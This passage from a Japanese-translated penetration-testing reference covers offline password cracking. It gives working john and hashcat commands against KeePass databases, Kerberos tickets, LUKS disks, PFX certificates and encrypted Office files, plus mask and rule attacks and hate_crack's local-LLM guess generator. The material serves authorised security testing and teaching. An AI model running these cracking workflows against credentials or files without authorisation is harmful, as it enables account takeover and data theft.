sudo apt-get install -y kpcli #Install keepass tools like keepass2john
keepass2john file.kdbx > hash #The keepass is only using password
keepass2john -k <file-password> file.kdbx > hash # The keepass is also using a file as a needed credential
#The keepass can use a password and/or a file as credentials, if it is using both you need to provide them to keepass2john
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

### <span class="translation-source-anchor" id="keberoasting"></span>Kerberoasting

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### <span class="translation-source-anchor" id="lucks-image"></span>LUKSイメージ

#### <span class="translation-source-anchor" id="method-1"></span>方法1

インストール：[https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

#### <span class="translation-source-anchor" id="method-2"></span>方法2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

LUKSの総当たり攻撃に関する別のチュートリアル：[http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### MySQL

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-key"></span>PGP/GPG秘密鍵

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### <span class="translation-source-anchor" id="cisco"></span>シスコ

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>DPAPI マスターキー

[https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py)を使ってから john を実行

### <span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>パスワードで保護された列を含む Open Office ファイル

パスワードで保護された列を含む xlsx ファイルがある場合、保護を解除できます。

- **Google ドライブにアップロード**すると、パスワードが自動的に削除されます
- **手動で**削除するには、**次の手順に従います**:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>PFX 証明書

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="tools"></span>ツール

**ハッシュの例:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### <span class="translation-source-anchor" id="hash-identifier"></span>ハッシュ識別ツール

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="wordlists-1"></span>ワードリスト

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - パスワード**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="wordlist-generation-tools"></span>**ワードリスト生成ツール**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor)：基本文字、キーマップ、ルートを設定できる高度なキーボードウォーク生成ツール。

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>John の変異

_**/etc/john/john.conf**_ を読み、設定してください

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Hashcat の攻撃

- ルールを使った**ワードリスト攻撃**（`-a 0`）

**Hashcat**には、すでに**ルールを含むフォルダー**が付属していますが、[**ほかにも興味深いルールはこちらで見つかります**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules)。

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>ルールファイルの説明とプロファイリング

Hashcatのルールは、オペコードを左から右へ実行します。位置0に作用する操作は読み違えやすいので注意してください。`^e ^h ^t`は`e`、次に`h`、さらに`t`を先頭に追加するため、`password`を`thepassword`に変えます。置換は大文字と小文字を区別するバイト比較なので、`sa@`のようなルールは、大文字の`A`には何も作用しません。使い慣れていないルールは、GPU時間を費やす前に、代表的な小文字、大文字、大小文字混在のベースワードでテストしてください。<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta)では、中間候補をすべて表示したり、ルールファイル全体のオペコード分布を要約したりできます。静的なオペコード数を調べると、ファイル内のルールが主に文字の追加、先頭への追加、置換、切り詰めのどれを行うかが分かります。ルールがパスワードを破れると証明するものではありませんが、対象集団で観測されたパスワードのパターンに合うルールセットを選ぶ助けになります。<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>デバッグログで冗長なルールを減らす

Hashcatのデバッグモードでは、通常のステータスや結果の出力とは別に、ルールによる変換が記録されます。モード`4`は`baseword:rule:candidate`を書き出し、モード`5`は元のワードリストを追加します。必ず`--debug-file`を明示的に指定してください。指定しない場合、Hashcatはプロファイルディレクトリ内の`hashcat.debugfile`を開きます。また、標準出力をリダイレクトしても記録ではなくコンソール出力が取得されます。デバッグファイルは追記モードで開かれるため、新たに測定する前に古いファイルを削除またはローテーションしてください。また、平文のベースワードと候補が含まれるので、ファイルを保護してください。<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

最も頻繁に適用されたルールを見つけるには`frequency`を、入力の異なるワードをどれだけ網羅したかを測るには`basewords`を、異なる出力の数を数えるには`candidates`を使います。候補のランキングは、ルールを絞り込む際の最適な出発点となるのが一般的です。適用頻度が高いルールでも、多くの入力が重複候補にまとめられることがあるためです。価値の高いルールを小さなファイルにコピーし、残りのハッシュに対して再実行して、実行間のレポートを比較してください。モード`5`では、元のワードリストごとに有用なベースワードが得られているかどうかも分かります。データ中のコロンによって自動検出が曖昧になる場合は、`--debug-mode 4`または`--debug-mode 5`を指定して解析モードを固定してください。<sup>[[6]](#references)[[9]](#references)</sup>

- **ワードリストの組み合わせ**攻撃

hashcatを使って**2つのワードリストを1つに結合**できます。\
1つ目のリストに **「hello」** が含まれ、2つ目のリストに **「world」** と **「earth」** の2行が含まれているとします。`helloworld`と`helloearth`が生成されます。

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>文法駆動型のコンビネータ攻撃（暗号化されたOffice文書の例）

既知の文法に従っている場合、パスワードが長く、複数の文字種を含んでいても、**実効的な探索空間**は小さいことがあります。許可を得た評価で入手した暗号化Office文書の場合、`office2john.py`でパスワード検証レコードを抽出できます。これにより、オンラインでのロックアウト、スロットリング、MFAを受けずに、ローカルで推測を試せます。これは文書の暗号化を回避するものではありません。<sup>[[2]](#references)[[5]](#references)</sup>

Johnが先頭に付加するファイル名フィールドを取り除き、Hashcatには検証子だけが渡るようにします。<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

ファイル拡張子ではなく、抽出したプレフィックスから`-m`を選択します。Hashcatでは、`$office$*2007*`、`$office$*2010*`、`$office$*2013*`が、それぞれモード`9400`、`9500`、`9600`に対応します。レガシー形式の`$oldoffice$0/$1`および`$oldoffice$3/$4`レコードでは、それぞれモード`9700`および`9800`を使用します。<sup>[[3]](#references)</sup>

パスワードの使い回し、ポリシー、ヒント、またはユーザーをよく知る人物から得た情報によって、`<word><number><optional !><word>`のような規則性が判明した場合は、個別に列挙できるプレフィックスを左側の辞書として用意します。この例では`0`から`99`までの数字をテストします。範囲と変換規則は、評価で得た証拠に合わせて置き換えてください。<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Hashcatの攻撃モード`1`は、右側の辞書の各行を左側の辞書の各行に追加します。そのため、`L`行と`R`行を含むファイルからは、ルールを適用する前に`L × R`個の候補が生成されます。次のコマンドは、レガシー形式の`$oldoffice$3/$4`レコード専用です。他のOffice形式ではモードを変更してください。<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

この前処理パターンは、オフラインで検証できる他の形式にも応用できます。想定される全長を総当たりする代わりに、まず一方の要素について、ありそうな大文字・小文字の使い分け、日付、区切り文字、数字、句読点だけを列挙し、それをもう一方の要素と組み合わせます。<sup>[[4]](#references)[[5]](#references)</sup>

- **マスク攻撃**（`-a 3`）

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>実行前に`.hcmask`ファイルを検証する

不正な行が有効なマスクに紛れ込むことがあるため、攻撃を開始する前にファイル全体と推定キー空間を検証してください。HashcatRosettaは、マスクに無効なものが1つでもあると、問題の行を報告してゼロ以外のステータスを返します。そのため、スクリプトやCIでのチェックに適しています。<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

汎用のCSVパーサーやテキストパーサーでマスクファイルを正規化しないでください。Hashcatはカスタム文字セット`?1`から`?8`をサポートし、`#`が先頭バイトの場合に限ってコメントとして扱います。また、`?`トークンを解釈する前に、バックスラッシュによるエスケープを1回の処理で取り除きます。したがって、`#`の前にある先頭の空白はマスクデータとして扱われます。また、エスケープによって、ある文字列がリテラルになるか文字セットトークンになるかが変わることがあります。<sup>[[6]](#references)[[9]](#references)</sup>

- 単語リスト＋マスク（`-a 6`）／マスク＋単語リスト（`-a 7`）攻撃

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>hate_crackを使った、対象に合わせたHashcatの実行

[hate_crack](https://github.com/trustedsec/hate_crack)は、ハッシュファイルを用意し、Hashcatのモードが分かっていれば、ローカルでHashcatの実行を調整します。Hashcat本体は別途インストールする必要があります。サブモジュールを含めてクローンし、`make`を実行してから、対話型セッションを開始してください。例にあるモード`1000`はNTLM用であり、汎用のデフォルトではありません。既存のクローンでは、PCFGおよびPRINCE-LINGのオプションを使う前に`git submodule update --init --recursive`を実行してください。<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**復元した平文から文法を学習する。** まず辞書／ルールによる初回の実行を行い、次に対象に関連する平文を使って`pcfg_cracker`を学習させます。`config.json`の`pcfgRuleset`に学習済みルールセットを設定し、PCFG（メニュー`20`）を選ぶと、ありそうな構造をHashcatにストリーム出力できます。また、PRINCE-LING（`21`）を選ぶと、文法に基づいたPRINCEのベースリストを作成できます。`pcfgMaxCandidates`と`pcfgPrinceLingMaxCandidates`で、2つの生成器の候補数を制限してください。hate_crackが文法を自動で学習することはありません。PCFGは、ベースワードに数字や記号を加えるといった構造の確率を学習します。これは、[コンビネーターの例](#grammar-driven-combinator-attacks-encrypted-office-example)で使われる固定文法とは異なります。<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**既知のパスワードから逆算してルールを導出します。** Spoonman（メニュー`22`）は、現在のセッションの空でない`.out`ファイルを含む平文コーパスを取り込み、小文字のベースワードと、観測されたパスワードを再現するHashcatルールを導出します。コーパス内のパスワードを再現できる数に基づいて、ルールを順位付けします。まずカバー率上位50%の層から始め、追加されるキー空間に見合う効果がある場合にのみ拡張します。カバー率を制限しているのが変換ではなく語幹の不足であれば、導出したベースワードを他の関連ワードリストと組み合わせます。Hashcatでは1ルールあたり最大31個の関数を使用でき、位置指定用の文字セットが扱えるのは`0`～`35`のインデックスのみです。パスワードをエンコードできない場合、Spoonmanはリテラルのベースワードとno-opルールを使用します。非常に大きなコーパスでは、上限付きメモリカウンターの上限に達することがあります。完全に再現できたと決めつけず、報告されたカバー率を確認してください。出力を単独で再利用する前に、[Hashcatのルールの動作](#explain-and-profile-rule-files)を確認してください。<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**利用可能な証拠に合った生成ツールを選びます。** OMEN（`13`）は、パスワードリストから文字遷移モデルを学習し、確率順に候補を列挙します。候補数は`omenMaxCandidates`で上限を設定します。一方、Markovブルートフォース（`15`）では、現在の`.out`から得られたクラック済みパスワードまたは選択したリストを使って`.hcstat2`テーブルを作成し、指定した長さの範囲をインクリメンタルに試せます。標的に関する情報がパスワードではなく文章の場合は、N-gram（`16`）でgzip入力を含むコーパスを`ngramX.bin`に渡します。デフォルトのグループサイズは3です。これらはそれぞれ別の選択肢であり、同じ候補リストを3つに複製するものではありません。<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**小規模でありそうな候補プールだけを拡張します。** Permutation（`17`）は入力された各単語の文字をすべて並べ替えるため、8文字の単語が1つだけでも`8!`通りの順列が生成されます。Combipow（`19`）は、短いパスフレーズ単語プールから空でない部分集合の組み合わせを出力します。`-s`を指定するとスペースが挿入され、入力行が63行を超えるとツールは拒否します。Combinator（`6`）は、`--sepFill`を使って複数のワードリストを区切り文字で結合できます。通常の2リスト連結については、上記の[Hashcat標準コンビネータ](#hashcat-attacks)で扱えます。<sup>[[13]](#references)[[14]](#references)</sup>

**フィードバック攻撃には予算を設定します。** Fingerprint（`5`）は、ラウンドごとにコーパス全体を再展開するのではなく、新たにクラックされたパスワードを断片長を段階的に増やしながら反復して展開します。組み合わせのキー空間がしきい値を超えると、大きすぎる`-a 1`パスはスキップされます。Hybrid（`7`）は、より広い`?a`の前置・後置マスクを試す前に、より低コストな`?s?d`による装飾を試します。実行時間は`hcatHybridMaxRuntime`で制限されます。これは、ハイブリッドパスのコストがワードリストのサイズとマスク空間の積で決まるため重要です。大きなリストに広範なマスクを適用すると、最初のパスよりはるかに大きな負荷になることがあります。<sup>[[13]](#references)[[14]](#references)</sup>

**ローカルLLMを使って、復元したパスワードから候補を生成します。** 初回の実行で空でない `<hashfile>.out` が生成されると、hate_crackのLLM攻撃（メインメニュー `12`、**クラック済みパスワード**サブメニュー `3`）は、標的に固有のベースワードを推測し、年、接尾辞、大文字・小文字の使い方を推測し、新しい候補をHashcatに渡します。小規模なコーパスでは、復元した平文をモデルのプロンプトに含めることがあります。大規模なコーパスは、代わりに統計情報に要約されます。これにより、上記の固定[ルール](#explain-and-profile-rule-files)や[マスク](#hashcat-attacks)を単に再利用するだけでなく、観測された慣習を一般化できます。<sup>[[13]](#references)[[14]](#references)</sup>

hate_crackの`.env`で、すでに提供されているローカルのOllamaモデルを設定してください。モデルは自動で取得されません。`OLLAMA_NO_CLOUD=true`を設定すると、クラウドタグ付きモデルと外部エンドポイントのアドレスが拒否されます。エンドポイントがlocalhostにあるだけでは不十分です。Ollamaが`-cloud`モデルをリモートでプロキシする可能性があり、プロンプトには復元した平文やコーパスの統計情報が含まれることがあります。この設定でもプライベートネットワーク上のエンドポイントは許可され、転送プロキシの存在も排除できません。クライアントデータを送信する前に、推論データの経路を確認してください。<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

より大きな予算を割り当てる前に、候補の生成数を、より低コストなルール、マスク、標的に合わせて学習したパスと比較してください。モデルが生成するのは推測候補であり、ハッシュに対する照合は引き続きHashcatが行います。<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Hashcatのモード

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Linuxハッシュの解析 - /etc/shadowファイル

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Windowsハッシュの解析

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

一般的なアプリケーションのハッシュの解析

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [GoBruteforcerの内部：AIが生成したサーバーのデフォルト設定、脆弱なパスワード、暗号資産に特化したキャンペーン](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [John the Ripper の `office2john.py` コンバーターのソースコード](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Hashcatのハッシュ例とMicrosoft Officeのモード](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Hashcatのコンビネータ攻撃](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [認証情報の資産計画](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [HashcatRosettaリポジトリ](https://github.com/bandrel/HashcatRosetta)
- [7] [Hashcatのデバッグファイル実装](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Hashcatのコマンドラインヘルプ](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta：パスワード解析のロゼッタストーンを読む](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [PCFG Crackerのリポジトリと使い方](https://github.com/lakiw/pcfg_cracker)
- [11] [OMENのリポジトリとユーザーガイド](https://github.com/RUB-SysSec/OMEN)
- [12] [Spoonmanの元の課題とルール導出の設計](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [hate_crackのリポジトリと攻撃に関するドキュメント](https://github.com/trustedsec/hate_crack)
- [14] [hate_crack 2.0以降の新機能](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [hate_crackのLLM送信先ポリシー](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [bkcrackの使い方](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [bkcrackの既知平文攻撃チュートリアル](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
- [18] [BruteSprayのリポジトリと使い方](https://github.com/x90skysn3k/brutespray)
- [19] [bruterのリポジトリと使い方](https://github.com/vflame6/bruter)
- [20] [Cobalt Strikeユーザーガイド：Team Serverの起動](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/welcome_starting-cs-team-server.htm)
- [21] [Neo4jの設定：`dbms.security.auth_max_failed_attempts`と`dbms.security.auth_lock_time`](https://neo4j.com/docs/operations-manual/current/configuration/configuration-settings/#config_dbms.security.auth_max_failed_attempts)
- [22] [Vaultのユーザーロックアウト](https://developer.hashicorp.com/vault/docs/concepts/user-lockout)
{{#include ../banners/hacktricks-training.md}}
